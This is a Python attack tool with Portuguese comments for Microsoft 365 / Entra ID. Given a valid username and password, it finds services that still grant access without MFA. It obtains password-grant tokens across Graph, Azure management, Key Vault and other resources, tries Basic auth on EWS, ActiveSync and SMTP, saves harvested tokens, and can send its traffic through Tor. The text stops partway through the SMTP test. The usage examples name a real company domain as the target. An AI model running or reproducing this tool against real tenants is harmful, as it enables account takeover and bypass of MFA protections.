#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
o365_mfa_gap_matrix.py

Teste autorizado de lacunas de MFA / Conditional Access no Microsoft Entra ID
(Office 365 / Azure).

Cenário: voce tem usuario + senha validos, mas NAO consegue completar MFA.
Objetivo: descobrir quais recursos (audiences) e protocolos ainda aceitam
autenticacao so com senha, ou seja, onde a politica de MFA/CA nao alcanca.

Subcomandos:
  recon       Reconhecimento publico do tenant (sem credenciais).
  matrix      Matriz de aquisicao de token por recurso via ROPC (senha).
  legacy      Testes de protocolos legados: EWS, Autodiscover, ActiveSync,
              SMTP AUTH, IMAP, POP.
  devicecode  Fluxo device code para um recurso (quando ROPC esta bloqueado).
  spo         Descobre o host REAL do SharePoint e testa _api (web/site/lists/search).
  check-all   Executa todas as fases de uma vez: matriz de recursos, varredura de
              client-id, endpoint v1 (resource=) e protocolos legados.

O tenant_name real (label do *.onmicrosoft.com) e obtido em
https://azmap.dev/api/tenant?domain=X&extract=true e usado para derivar
<tenant_name>.onmicrosoft.com, <tenant_name>.sharepoint.com e
<tenant_name>-my.sharepoint.com. Isso evita AADSTS500011 em dominios vanity
(viveo.com.br -> tenant_name cmhospitalar). Use --no-azmap para nao enviar
o dominio do alvo a um servico de terceiros.

Exemplos:
  python3 o365_mfa_gap_matrix.py --check-all --tenant viveo.com.br --user alice@viveo.com.br
  python3 o365_mfa_gap_matrix.py --check-all --tenant X --user Y --dry-run
  python3 o365_mfa_gap_matrix.py recon --tenant viveo.com.br --related
  python3 o365_mfa_gap_matrix.py recon --tenant contoso.com
  python3 o365_mfa_gap_matrix.py matrix --tenant contoso.com --user alice@contoso.com --probe
  python3 o365_mfa_gap_matrix.py legacy --tenant contoso.com --user alice@contoso.com
  python3 o365_mfa_gap_matrix.py devicecode --tenant contoso.com --resource graph
  python3 o365_mfa_gap_matrix.py spo --tenant contoso.com --user alice@contoso.com --onedrive

Senha: variavel de ambiente O365_PASSWORD ou prompt interativo.
A senha nunca vai em argv e nunca e gravada em disco.

Protecao contra lockout:
  - O script faz UMA unica tentativa de preflight.
  - Se o preflight indicar credencial invalida, ele ABORTA (nao insiste).
  - Ha delay entre requisicoes (--delay, padrao 3s).

Uso somente em ativos com autorizacao explicita.
"""

import argparse
import base64
import getpass
import imaplib
import json
import os
import poplib
import random
import re
import smtplib
import socket
import ssl
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from datetime import datetime, timezone

UA = "o365-mfa-gap-matrix/1.0 (authorized-security-test)"
DEFAULT_CLIENT = "d3590ed6-52b3-4102-aeff-aad2292ab01c"  # Microsoft Office (public client)

LOGIN = "https://login.microsoftonline.com"
TOKEN_URL = LOGIN + "/{tenant}/oauth2/v2.0/token"
DEVICECODE_URL = LOGIN + "/{tenant}/oauth2/v2.0/devicecode"
REALM_URL = LOGIN + "/getuserrealm.srf"
OPENID_URL = LOGIN + "/{tenant}/v2.0/.well-known/openid-configuration"
AZMAP_URL = "https://azmap.dev/api/tenant"  # mapeia dominio -> tenant_name/tenant_id (servico externo)

EWS_FINDITEM = """<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"
               xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types">
  <soap:Header>
    <t:RequestServerVersion Version="Exchange2013" />
  </soap:Header>
  <soap:Body>
    <FindItem Traversal="Shallow" xmlns="http://schemas.microsoft.com/exchange/services/2006/messages">
      <ItemShape><t:BaseShape>IdOnly</t:BaseShape></ItemShape>
      <ParentFolderIds><t:DistinguishedFolderId Id="inbox" /></ParentFolderIds>
    </FindItem>
  </soap:Body>
</soap:Envelope>"""

# ---------------------------------------------------------------------------
# Catalogo de recursos (audiences) testados
# ---------------------------------------------------------------------------
RESOURCES = [
    {
        "key": "graph",
        "label": "Microsoft Graph",
        "scope": "https://graph.microsoft.com/.default",
        "probes": [
            ("GET", "https://graph.microsoft.com/v1.0/me?$select=id,displayName,userPrincipalName,mail", None),
            ("GET", "https://graph.microsoft.com/v1.0/organization?$select=id,displayName,verifiedDomains", None),
            ("GET", "https://graph.microsoft.com/v1.0/identity/conditionalAccess/policies", None),
        ],
    },
    {
        "key": "aadgraph",
        "label": "Azure AD Graph (legacy)",
        "scope": "https://graph.windows.net/.default",
        "probes": [
            ("GET", "https://graph.windows.net/{tenant}/users?api-version=1.6&$top=1", None),
            ("GET", "https://graph.windows.net/{tenant}/directoryRoles?api-version=1.6", None),
        ],
    },
    {
        "key": "arm",
        "label": "Azure Resource Manager",
        "scope": "https://management.azure.com/.default",
        "probes": [
            ("GET", "https://management.azure.com/subscriptions?api-version=2020-01-01", None),
            ("GET", "https://management.azure.com/tenants?api-version=2020-01-01", None),
        ],
    },
    {
        "key": "exchange",
        "label": "Exchange Online (EWS/OWA)",
        "scope": "https://outlook.office365.com/.default",
        "probes": [
            ("EWS", "https://outlook.office365.com/EWS/Exchange.asmx", None),
        ],
    },
    {
        "key": "sharepoint",
        "label": "SharePoint Online",
        "scope": "https://{sp_host}/.default",
        "probes": [
            ("GET", "https://{sp_host}/_api/web", None),
        ],
    },
    {
        "key": "devops",
        "label": "Azure DevOps",
        "scope": "499b84ac-1321-427f-aa17-267ca6975798/.default",
        "probes": [
            ("GET", "https://app.vssps.visualstudio.com/_apis/profile/profiles/me?api-version=7.1", None),
        ],
    },
    {
        "key": "powerbi",
        "label": "Power BI Service",
        "scope": "https://analysis.windows.net/powerbi/api/.default",
        "probes": [
            ("GET", "https://api.powerbi.com/v1.0/myorg/groups", None),
        ],
    },
    {
        "key": "keyvault",
        "label": "Azure Key Vault",
        "scope": "https://vault.azure.net/.default",
        "probes": [],
    },
    {
        "key": "storage",
        "label": "Azure Storage",
        "scope": "https://storage.azure.com/.default",
        "probes": [],
    },
    {
        "key": "cognitive",
        "label": "Azure Cognitive Services",
        "scope": "https://cognitiveservices.azure.com/.default",
        "probes": [],
    },
]

EXTENDED_RESOURCES = [
    {
        "key": "teams",
        "label": "Microsoft Teams",
        "scope": "https://api.spaces.skype.com/.default",
        "probes": [],
    },
    {
        "key": "asm",
        "label": "Azure Service Management (classic)",
        "scope": "https://management.core.windows.net/.default",
        "probes": [],
    },
    {
        "key": "outlook_rest",
        "label": "Outlook REST (outlook.office.com)",
        "scope": "https://outlook.office.com/.default",
        "probes": [],
    },
]

# ---------------------------------------------------------------------------
# Interpretacao de AADSTS
# status: TOKEN | MFA | BLOCKED | BAD | OTHER
# ---------------------------------------------------------------------------
AADSTS = {
    "50076": ("MFA", "MFA exigido por Conditional Access", "credencial valida; MFA barrou o recurso"),
    "50074": ("MFA", "Autenticacao forte exigida", "credencial valida; MFA barrou o recurso"),
    "50079": ("MFA", "Usuario precisa registrar MFA", "credencial valida; conta sem metodo de MFA"),
    "50072": ("MFA", "Usuario precisa registrar segundo fator", "credencial valida; conta sem metodo de MFA"),
    "50158": ("MFA", "Desafio de seguranca externo nao satisfeito (ADFS/terceiro)", "credencial valida"),
    "50126": ("BAD", "Usuario ou senha invalidos", "pode ser senha errada OU ROPC indisponivel (dominio federado)"),
    "50034": ("BAD", "Usuario nao existe no tenant", "verifique o UPN"),
    "50055": ("BAD", "Senha expirada", "credencial valida, mas senha vencida"),
    "50057": ("BAD", "Conta desabilitada", "credencial valida, conta bloqueada"),
    "50053": ("BAD", "Conta bloqueada por smart lockout", "PARE: novas tentativas pioram o bloqueio"),
    "53003": ("BLOCKED", "Bloqueado por politica de Conditional Access", "credencial valida; CA bloqueou (ex.: legacy auth)"),
    "53000": ("BLOCKED", "Dispositivo nao compliant", "credencial valida; CA exige dispositivo compliant"),
    "53001": ("BLOCKED", "Dispositivo nao entrou no dominio/Entra", "credencial valida; CA exige dispositivo"),
    "53002": ("BLOCKED", "Aplicativo cliente nao aprovado pela CA", "credencial valida; CA exige app aprovado"),
    "65001": ("OTHER", "Consentimento necessario", "token nao emitido por falta de consentimento"),
    "500011": ("OTHER", "Service principal do recurso nao existe no tenant", "recurso nao provisionado OU host errado (SharePoint usa <prefixo>.sharepoint.com, nunca o dominio de e-mail)"),
    "700016": ("OTHER", "Aplicativo cliente nao existe no tenant", "client_id single-tenant"),
    "7000218": ("OTHER", "Cliente confidencial exige secret/assertion", "client_id inadequado para ROPC"),
    "90002": ("OTHER", "Tenant nao encontrado", "verifique dominio/tenant id"),
    "9002325": ("OTHER", "Redemption cross-origin bloqueada (SPA)", "client_id inadequado para ROPC"),
    "9002327": ("OTHER", "Redemption cross-origin bloqueada (SPA)", "client_id inadequado para ROPC"),
    "50020": ("OTHER", "Conta guest nao suportada neste fluxo", "use a conta no tenant home"),
    "16000": ("OTHER", "Interacao obrigatoria (multiplas contas)", "execute device code"),
}

STATUS_PT = {
    "TOKEN": "TOKEN EMITIDO",
    "MFA": "MFA EXIGIDO",
    "BLOCKED": "BLOQUEADO CA",
    "BAD": "FALHA CREDENCIAL",
    "OTHER": "OUTRO",
}


def now_utc():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def jitter_sleep(delay):
    time.sleep(max(0.0, delay) + random.uniform(0.0, 0.8))


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def _http_socks_handler():
    """Return a PySocks urllib handler when SHADOWSPRAY_HTTP_PROXY holds a socks
    URL, else None.

    The gap-matrix uses raw urllib, and urllib's default opener reads the *_PROXY
    env vars and treats a ``socks5h://`` value as an HTTP proxy (which it is not) —
    sending HTTP bytes to Tor's SOCKS port ("Socks version 67 not recognized") and
    failing every request. So HTTP(S) is always routed through this explicit
    PySocks handler instead, and env proxies are disabled (see http_request). Raw
    SMTP/IMAP/POP sockets are unaffected and egress directly, by design.
    """
    raw = os.environ.get("SHADOWSPRAY_HTTP_PROXY", "").strip()
    if not raw:
        return None
    parsed = urllib.parse.urlparse(raw)
    if not parsed.scheme.startswith("socks") or not parsed.hostname:
        return None
    try:
        import socks  # PySocks
        from sockshandler import SocksiPyHandler
    except Exception:  # noqa: BLE001
        return None
    ptype = socks.SOCKS4 if parsed.scheme.startswith("socks4") else socks.SOCKS5
    rdns = parsed.scheme in ("socks5h", "socks4a")
    return SocksiPyHandler(ptype, parsed.hostname, parsed.port or 9050, rdns=rdns)


def http_request(url, method="GET", headers=None, data=None, timeout=20, follow=False):
    merged = {"User-Agent": UA}
    merged.update(headers or {})
    req = urllib.request.Request(url, data=data, method=method, headers=merged)
    # ProxyHandler({}) disables env *_PROXY (urllib can't speak SOCKS from them);
    # a SOCKS egress, when configured, is added as an explicit PySocks handler.
    handlers = [urllib.request.ProxyHandler({})]
    socks_handler = _http_socks_handler()
    if socks_handler is not None:
        handlers.append(socks_handler)
    if not follow:
        handlers.append(NoRedirect())
    opener = urllib.request.build_opener(*handlers)
    try:
        with opener.open(req, timeout=timeout) as resp:
            body = resp.read(200000).decode("utf-8", "replace")
            return resp.status, {k.lower(): v for k, v in resp.headers.items()}, body
    except urllib.error.HTTPError as exc:
        body = exc.read(200000).decode("utf-8", "replace")
        return exc.code, {k.lower(): v for k, v in exc.headers.items()}, body
    except Exception as exc:  # noqa: BLE001
        return None, {}, "{}: {}".format(type(exc).__name__, exc)


def post_form(url, fields, timeout=20):
    body = urllib.parse.urlencode(fields).encode("utf-8")
    headers = {
        "Content-Type": "application/x-www-form-urlencoded",
        "Accept": "application/json",
        "User-Agent": UA,
    }
    return http_request(url, method="POST", headers=headers, data=body, timeout=timeout)


def classify(body_text):
    """Retorna (status, aadsts, detalhe)."""
    code = None
    desc = ""
    try:
        payload = json.loads(body_text)
        desc = payload.get("error_description") or payload.get("error") or ""
        codes = payload.get("error_codes") or []
        if codes:
            code = "AADSTS{}".format(codes[0])
    except Exception:  # noqa: BLE001
        desc = body_text or ""
    if not code:
        match = re.search(r"AADSTS(\d+)", desc)
        if match:
            code = "AADSTS{}".format(match.group(1))
    key = code.replace("AADSTS", "") if code else ""
    status, short, note = AADSTS.get(key, ("OTHER", "Erro nao mapeado", "inspecione a resposta bruta"))
    clean = re.sub(r"\s+", " ", desc).strip()
    return status, code or "-", "{} | {} | {}".format(short, clean[:240], note)


def get_password(user):
    env = os.environ.get("O365_PASSWORD")
    if env:
        return env
    if not sys.stdin.isatty():
        sys.exit("Defina O365_PASSWORD (a senha nao deve ir em argv).")
    return getpass.getpass("Senha de {}: ".format(user))


def normalize_host(value):
    if not value:
        return None
    host = value.strip().lower()
    if "://" in host:
        host = urllib.parse.urlparse(host).hostname or ""
    host = host.split("/")[0].split(":")[0].strip(".")
    return host or None


def azmap_domain(value):
    """Extrai o dominio de um UPN, URL ou dominio simples."""
    if not value:
        return None
    val = value.strip().lower()
    if "@" in val:
        val = val.split("@", 1)[1]
    if "://" in val:
        val = urllib.parse.urlparse(val).hostname or ""
    val = val.split("/")[0].split(":")[0].strip(".")
    return val or None


_AZMAP_CACHE = {}


def azmap_lookup(domain, timeout=15, enabled=True, quiet=False):
    """Consulta https://azmap.dev/api/tenant?domain=X&extract=true.

    Retorna dict com tenant_id, tenant_name, brand_name, domain,
    related_domains e related_count; ou None quando indisponivel.

    OPSEC: o dominio do alvo e enviado a um servico de terceiros. Use
    --no-azmap quando o engagement nao permitir essa divulgacao.
    """
    dom = azmap_domain(domain)
    if not enabled or not dom:
        return None
    if dom in _AZMAP_CACHE:
        return _AZMAP_CACHE[dom]
    url = AZMAP_URL + "?" + urllib.parse.urlencode({"domain": dom, "extract": "true"})
    st, _hdrs, body = http_request(url, headers={"Accept": "application/json"}, timeout=timeout)
    if st != 200:
        if not quiet:
            print("    [!] azmap.dev indisponivel (HTTP {}); seguindo sem tenant_name.".format(st))
        return None
    try:
        data = json.loads(body)
    except Exception:  # noqa: BLE001
        if not quiet:
            print("    [!] azmap.dev retornou resposta nao-JSON.")
        return None
    if not isinstance(data, dict) or not data.get("tenant_name"):
        if not quiet:
            print("    [!] azmap.dev sem tenant_name para {}.".format(dom))
        return None
    _AZMAP_CACHE[dom] = data
    return data


def azmap_hosts(azmap):
    """Deriva os hosts reais a partir do tenant_name."""
    if not azmap or not azmap.get("tenant_name"):
        return {}
    name = azmap["tenant_name"].strip().lower()
    return {
        "org": name + ".onmicrosoft.com",
        "sharepoint": name + ".sharepoint.com",
        "onedrive": name + "-my.sharepoint.com",
        "admin": name + "-admin.sharepoint.com",
    }


def sp_host_for(tenant, override, azmap=None):
    """Deriva o host do SharePoint a partir do tenant.

    O resource principal do SharePoint NAO e o dominio de e-mail: e sempre
    <prefixo>.sharepoint.com, onde <prefixo> e o tenant_name (label inicial do
    *.onmicrosoft.com original). Para dominio vanity o primeiro label do
    dominio e apenas heuristica: viveo.com.br -> viveo.sharepoint.com, quando
    o tenant_name real e cmhospitalar -> cmhospitalar.sharepoint.com.
    """
    host = normalize_host(override)
    if host:
        return host
    hosts = azmap_hosts(azmap)
    if hosts:
        return hosts["sharepoint"]
    first = tenant.strip().lower().split(".")[0]
    return first + ".sharepoint.com"


def candidate_spo_hosts(tenant, azmap=None):
    """Lista candidatos, priorizando o tenant_name do azmap."""
    names = []
    hosts = azmap_hosts(azmap)
    if hosts:
        names.append(hosts["sharepoint"][: -len(".sharepoint.com")])
    first = tenant.strip().lower().split(".")[0]
    if first not in names:
        names.append(first)
    out = []
    for name in names:
        out.append(name + ".sharepoint.com")
        out.append(name + "-my.sharepoint.com")
    return out


def dns_ok(host):
    try:
        socket.getaddrinfo(host, 443)
        return True
    except OSError:
        return False


def discover_spo_host(graph_token, timeout):
    """Le o hostname real do SharePoint via Graph (/sites/root e /sites)."""
    if not graph_token:
        return None
    urls = [
        "https://graph.microsoft.com/v1.0/sites/root?$select=siteCollection,webUrl",
        "https://graph.microsoft.com/v1.0/sites?search=*&$select=siteCollection,webUrl&$top=10",
    ]
    for url in urls:
        st, _hdrs, body = http_request(
            url,
            headers={"Authorization": "Bearer " + graph_token, "Accept": "application/json"},
            timeout=timeout,
        )
        if st != 200:
            continue
        try:
            data = json.loads(body)
        except Exception:  # noqa: BLE001
            continue
        items = data.get("value") if isinstance(data.get("value"), list) else [data]
        for item in items:
            if not isinstance(item, dict):
                continue
            host = ((item.get("siteCollection") or {}).get("hostname") or "").lower()
            if host:
                return host
            match = re.match(r"https://([^/]+)", item.get("webUrl") or "")
            if match:
                return match.group(1).lower()
    return None


def resolve_spo_host(tenant, override, graph_token, timeout, azmap=None):
    """Retorna (host, origem).

    Ordem: --sharepoint-host -> azmap tenant_name -> Graph /sites/root -> DNS.
    DNS apenas prova que o host existe; NAO prova que pertence ao tenant
    alvo (um <prefixo>.sharepoint.com pode ser de outra organizacao).
    """
    host = normalize_host(override)
    if host:
        return host, "informado (--sharepoint-host)"
    hosts = azmap_hosts(azmap)
    if hosts:
        return hosts["sharepoint"], "azmap tenant_name"
    discovered = discover_spo_host(graph_token, timeout)
    if discovered:
        return discovered, "Graph /sites/root"
    for candidate in candidate_spo_hosts(tenant, azmap):
        if dns_ok(candidate):
            return candidate, "heuristica + DNS (existencia NAO prova propriedade)"
    return None, "nao resolvido"


# ---------------------------------------------------------------------------
# recon
# ---------------------------------------------------------------------------
def cmd_recon(args):
    print("[*] Recon publico do tenant: {}".format(args.tenant))
    entra_tenant = None
    st, hdrs, body = http_request(
        REALM_URL + "?" + urllib.parse.urlencode({"login": "probe@" + args.tenant, "json": "1"}),
        timeout=args.timeout,
    )
    realm = {}
    try:
        realm = json.loads(body)
    except Exception:  # noqa: BLE001
        pass
    if st == 200 and realm:
        print("    NameSpaceType : {}".format(realm.get("NameSpaceType")))
        print("    DomainName    : {}".format(realm.get("DomainName")))
        print("    CloudInstance : {}".format(realm.get("CloudInstanceName")))
        if realm.get("AuthURL"):
            print("    AuthURL       : {}".format(realm.get("AuthURL")))
        print("    Federation    : {}".format(realm.get("FederationBrandName") or "-"))
    else:
        print("    [!] Nao foi possivel ler getuserrealm (HTTP {}).".format(st))

    st2, _, body2 = http_request(OPENID_URL.format(tenant=args.tenant), timeout=args.timeout)
    if st2 == 200:
        try:
            cfg = json.loads(body2)
            issuer = cfg.get("issuer", "")
            match = re.search(r"/([0-9a-fA-F-]{36})(?:/|$)", issuer)
            entra_tenant = match.group(1) if match else None
            print("    Tenant ID     : {}".format(entra_tenant or issuer))
            print("    Auth endpoint : {}".format(cfg.get("authorization_endpoint")))
        except Exception:  # noqa: BLE001
            print("    [!] OpenID configuration ilegivel.")
    else:
        print("    [!] OpenID configuration HTTP {} (tenant invalido?).".format(st2))

    # --- azmap.dev: tenant_name real e dominios relacionados -------------
    print("\n[*] azmap.dev (tenant_name)")
    az = azmap_lookup(args.tenant, args.timeout, enabled=not args.no_azmap)
    if az:
        derived = azmap_hosts(az)
        print("    tenant_name   : {}".format(az.get("tenant_name")))
        print("    tenant_id     : {}".format(az.get("tenant_id")))
        print("    brand_name    : {}".format(az.get("brand_name")))
        print("    dominios rel. : {}".format(az.get("related_count")))
        print("    org           : {}".format(derived["org"]))
        print("    sharepoint    : {}".format(derived["sharepoint"]))
        print("    onedrive      : {}".format(derived["onedrive"]))
        if args.related:
            for dom in (az.get("related_domains") or []):
                print("      - {}".format(dom))
        # cross-check contra o issuer do Entra
        if entra_tenant and az.get("tenant_id"):
            if entra_tenant.lower() == az["tenant_id"].lower():
                print("    cross-check   : OK (tenant_id azmap == issuer Entra)")
            else:
                print("    cross-check   : DIVERGENTE (entra={} azmap={})".format(
                    entra_tenant, az["tenant_id"]))
                print("                    dominio pode estar em outro tenant ou dado desatualizado")
    elif not args.no_azmap:
        print("    indisponivel (siga com getuserrealm/OpenID)")
    else:
        print("    desativado (--no-azmap)")

    if str(realm.get("NameSpaceType", "")).lower() == "federated":
        print("\n[nota] NameSpaceType Federated => ROPC pode falhar mesmo com senha correta;")
        print("       prefira 'legacy' e 'devicecode' nesse cenario.")

    if args.report:
        write_report(args.report, {"tenant": args.tenant, "mode": "recon", "azmap": az,
                                   "entra_tenant_id": entra_tenant, "realm": realm,
                                   "results": [], "legacy": []})


# ---------------------------------------------------------------------------
# matrix
# ---------------------------------------------------------------------------
def request_token(tenant, client_id, user, password, scope, timeout):
    fields = {
        "client_id": client_id,
        "grant_type": "password",
        "username": user,
        "password": password,
        "scope": scope + " offline_access",
    }
    return post_form(TOKEN_URL.format(tenant=tenant), fields, timeout=timeout)


def parse_token(body_text):
    try:
        payload = json.loads(body_text)
    except Exception:  # noqa: BLE001
        return None
    if payload.get("access_token"):
        return payload
    return None


def run_probes(resource, token, tenant, sp_host, timeout):
    out = []
    for method, url_tpl, _ in resource.get("probes", []):
        url = url_tpl.format(tenant=tenant, sp_host=sp_host)
        headers = {"Authorization": "Bearer " + token, "User-Agent": UA, "Accept": "application/json"}
        if method == "EWS":
            headers["Content-Type"] = "text/xml; charset=utf-8"
            st, hdrs, body = http_request(
                url, method="POST", headers=headers, data=EWS_FINDITEM.encode("utf-8"), timeout=timeout
            )
            ok = st == 200 and ("NoError" in body or "FindItemResponse" in body)
            detail = "EWS HTTP {}".format(st)
            if "<ResponseCode>" in body:
                detail += " / {}".format(re.search(r"<ResponseCode>([^<]+)", body).group(1))
        else:
            st, hdrs, body = http_request(url, method=method, headers=headers, timeout=timeout)
            ok = st == 200
            detail = "HTTP {}".format(st)
        snippet = ""
        ctype = hdrs.get("content-type", "")
        if "json" in ctype:
            try:
                data = json.loads(body)
                if isinstance(data, dict):
                    if "displayName" in data or "userPrincipalName" in data:
                        snippet = "user={} upn={}".format(data.get("displayName"), data.get("userPrincipalName"))
                    elif "value" in data:
                        snippet = "items={}".format(len(data.get("value") or []))
            except Exception:  # noqa: BLE001
                pass
        elif st == 403:
            snippet = "token valido, porem sem permissao para este endpoint"
        out.append({"url": url, "http": st, "ok": ok, "detail": detail, "snippet": snippet})
    return out


def cmd_matrix(args):
    if not args.user:
        sys.exit("--user e obrigatorio no modo matrix.")
    tenant = args.tenant
    resources = list(RESOURCES) + (list(EXTENDED_RESOURCES) if args.extended else [])
    if args.only:
        wanted = {k.strip().lower() for k in args.only.split(",") if k.strip()}
        resources = [r for r in resources if r["key"] in wanted or r["label"].lower() in wanted]

    print("[*] Tenant : {}".format(tenant))
    print("[*] Usuario: {}".format(args.user))
    print("[*] Client : {}".format(args.client_id))
    print("[*] Recursos: {}".format(len(resources)))
    if args.dry_run:
        label = sp_host_for(tenant, args.sharepoint_host)
        for res in resources:
            print("    - {:<34} {}".format(res["key"], res["scope"].format(sp_host=label)))
        if not args.sharepoint_host:
            print("\n    [i] o prefixo acima e heuristico; em runtime o host vem do")
            print("        azmap tenant_name (ex.: viveo.com.br -> cmhospitalar.sharepoint.com)")
        print("\n[dry-run] Nenhuma requisicao enviada.")
        return 0

    # tenant_name real (ex.: viveo.com.br -> cmhospitalar) para derivar hosts
    az = azmap_lookup(tenant, args.timeout, enabled=not args.no_azmap, quiet=True)
    if az:
        derived = azmap_hosts(az)
        print("[*] azmap  : tenant_name={} tenant_id={} brand={}".format(
            az.get("tenant_name"), az.get("tenant_id"), az.get("brand_name")))
        print("            org={} | spo={} | onedrive={}".format(
            derived["org"], derived["sharepoint"], derived["onedrive"]))
    elif not args.no_azmap:
        print("[!] azmap.dev sem resposta; derivando hosts por Graph/DNS.")
    sp_host = sp_host_for(tenant, args.sharepoint_host, az)

    password = get_password(args.user)
    results = []
    tokens = {}

    # --- preflight unico -------------------------------------------------
    print("\n[*] Preflight (1 tentativa, Graph) para validar credencial...")
    st, hdrs, body = request_token(tenant, args.client_id, args.user, password, "https://graph.microsoft.com/.default", args.timeout)
    status, code, detail = classify(body)
    tok = parse_token(body)
    if tok:
        status = "TOKEN"
        detail = "token emitido sem MFA"
        tokens["graph"] = tok["access_token"]
    print("    HTTP {} | {} | {}".format(st, code, detail))

    if status == "BAD":
        if "50053" in (code or ""):
            print("\n[!] Conta bloqueada por smart lockout. Abortando.")
        elif args.skip_preflight:
            print("\n[!] ROPC retornou falha de credencial; matriz abortada para evitar lockout.")
            print("    Se a senha ja foi validada, use: legacy --skip-preflight (protocolos legados).")
        else:
            print("\n[!] Credencial invalida ou ROPC indisponivel. Abortando para evitar lockout.")
            print("    Se o dominio for federado (ADFS) ou voce ja validou a senha,")
            print("    use 'legacy --skip-preflight' para testar protocolos legados.")
        return 2

    results.append(
        {"key": "graph", "label": "Microsoft Graph", "scope": "https://graph.microsoft.com/.default",
         "status": status, "code": code, "http": st, "detail": detail, "probes": []}
    )

    # --- host real do SharePoint (evita AADSTS500011) --------------------
    if any(item["key"] == "sharepoint" for item in resources):
        spo_origin = "informado (--sharepoint-host)"
        if not args.sharepoint_host:
            resolved, spo_origin = resolve_spo_host(tenant, None, tokens.get("graph"), args.timeout, az)
            if resolved:
                sp_host = resolved
            else:
                print("\n[!] Host do SharePoint nao resolvido por azmap/Graph/DNS. Pulando SharePoint.")
                print("    Descubra o prefixo real e repita com --sharepoint-host <prefixo>.sharepoint.com")
                resources = [item for item in resources if item["key"] != "sharepoint"]
        if sp_host and any(item["key"] == "sharepoint" for item in resources):
            for item in resources:
                if item["key"] == "sharepoint":
                    item["scope"] = "https://{}/.default".format(sp_host)
            print("[*] SharePoint host: {} ({})".format(sp_host, spo_origin))

    # --- matriz ----------------------------------------------------------
    print("\n[*] Matriz de recursos (delay {:.1f}s entre requisicoes)".format(args.delay))
    print("    {:<32} {:<14} {}".format("RECURSO", "RESULTADO", "AADSTS / DETALHE"))
    print("    " + "-" * 100)
    for res in resources:
        if res["key"] == "graph":
            continue  # ja coberto pelo preflight (evita requisicao/linha duplicada)
        scope = res["scope"].format(sp_host=sp_host)
        st, hdrs, body = request_token(tenant, args.client_id, args.user, password, scope, args.timeout)
        status, code, detail = classify(body)
        tok = parse_token(body)
        if tok:
            status = "TOKEN"
            detail = "token emitido sem MFA"
            tokens[res["key"]] = tok["access_token"]
        print("    {:<32} {:<14} {} {}".format(res["label"][:32], STATUS_PT[status], code, detail[:110]))
        results.append(
            {"key": res["key"], "label": res["label"], "scope": scope, "status": status,
             "code": code, "http": st, "detail": detail, "probes": []}
        )
        jitter_sleep(args.delay)

    # --- probes ----------------------------------------------------------
    if args.probe and tokens:
        print("\n[*] Probes read-only com os tokens obtidos")
        for item in results:
            token = tokens.get(item["key"])
            if not token:
                continue
            res = next((r for r in resources if r["key"] == item["key"]), None)
            if not res or not res.get("probes"):
                continue
            print("    [{}]".format(item["label"]))
            for probe in run_probes(res, token, tenant, sp_host, args.timeout):
                flag = "OK " if probe["ok"] else "no "
                print("      {} {:<3} {} {}".format(flag, probe["http"], probe["url"][:90], probe["snippet"]))
                item["probes"].append(probe)
                jitter_sleep(min(args.delay, 1.5))

    # --- resumo ----------------------------------------------------------
    ok = [r for r in results if r["status"] == "TOKEN"]
    mfa = [r for r in results if r["status"] == "MFA"]
    blocked = [r for r in results if r["status"] == "BLOCKED"]
    other = [r for r in results if r["status"] not in ("TOKEN", "MFA", "BLOCKED")]

    print("\n[*] RESUMO")
    print("    SEM MFA (token emitido): {}".format(", ".join(r["label"] for r in ok) or "-"))
    print("    MFA exigido            : {}".format(", ".join(r["label"] for r in mfa) or "-"))
    print("    Bloqueado por CA       : {}".format(", ".join(r["label"] for r in blocked) or "-"))
    print("    Outros                 : {}".format(", ".join("{} ({})".format(r["label"], r["code"]) for r in other) or "-"))

    if ok:
        print("\n[!] Token emitido NAO prova acesso a dados. Use --probe ou os comandos do README")
        print("    para confirmar leitura real (Graph /me, AAD Graph /users, ARM /subscriptions etc.).")
    if args.save_tokens and tokens:
        path = os.path.expanduser(args.save_tokens)
        with open(path, "w", encoding="utf-8") as fh:
            json.dump({"tenant": tenant, "user": args.user, "obtained_at": now_utc(), "tokens": tokens}, fh)
        os.chmod(path, 0o600)
        print("\n[*] Tokens salvos em {} (0600). Apague ao final do teste.".format(path))

    if args.report:
        write_report(args.report, {"tenant": tenant, "user": args.user, "mode": "matrix",
                                   "azmap": az, "sharepoint_host": sp_host,
                                   "recon": None, "results": results, "legacy": []})
    return 0


# ---------------------------------------------------------------------------
# legacy
# ---------------------------------------------------------------------------
def basic_header(user, password):
    raw = "{}:{}".format(user, password).encode("utf-8")
    return "Basic " + base64.b64encode(raw).decode("ascii")


def legacy_ews(user, password, timeout):
    st, hdrs, body = http_request(
        "https://outlook.office365.com/EWS/Exchange.asmx",
        headers={"Authorization": basic_header(user, password), "User-Agent": UA},
        timeout=timeout,
    )
    return st, hdrs, body


def legacy_autodiscover(user, password, timeout):
    xml = (
        '<?xml version="1.0" encoding="utf-8"?>'
        '<Autodiscover xmlns="http://schemas.microsoft.com/exchange/autodiscover/outlook/requestschema/2006">'
        "<Request><EMailAddress>{}</EMailAddress>"
        "<AcceptableResponseSchema>http://schemas.microsoft.com/exchange/autodiscover/outlook/responseschema/2006a"
        "</AcceptableResponseSchema></Request></Autodiscover>"
    ).format(user)
    st, hdrs, body = http_request(
        "https://autodiscover-s.outlook.com/autodiscover/autodiscover.xml",
        method="POST",
        headers={
            "Authorization": basic_header(user, password),
            "Content-Type": "text/xml; charset=utf-8",
            "User-Agent": UA,
        },
        data=xml.encode("utf-8"),
        timeout=timeout,
    )
    return st, hdrs, body


def legacy_eas(user, password, timeout):
    st, hdrs, body = http_request(
        "https://outlook.office365.com/Microsoft-Server-ActiveSync",
        method="OPTIONS",
        headers={"Authorization": basic_header(user, password), "User-Agent": UA},
        timeout=timeout,
    )
    return st, hdrs, body


def legacy_smtp(user, password, timeout):
    ctx = ssl.create_default_context()
    try:
        srv = smtplib.SMTP("smtp.office365.com", 587, timeout=timeout)
        srv.ehlo()
        srv.starttls(context=ctx)
        srv.ehlo()
        code, resp = srv.login(user, password)
        srv.quit()
        return "OK", "{} {}".format(code, resp.decode("utf-8", "replace") if isinstance(resp, bytes) else resp)
    except smtplib.SMTPAuthenticationError as exc:
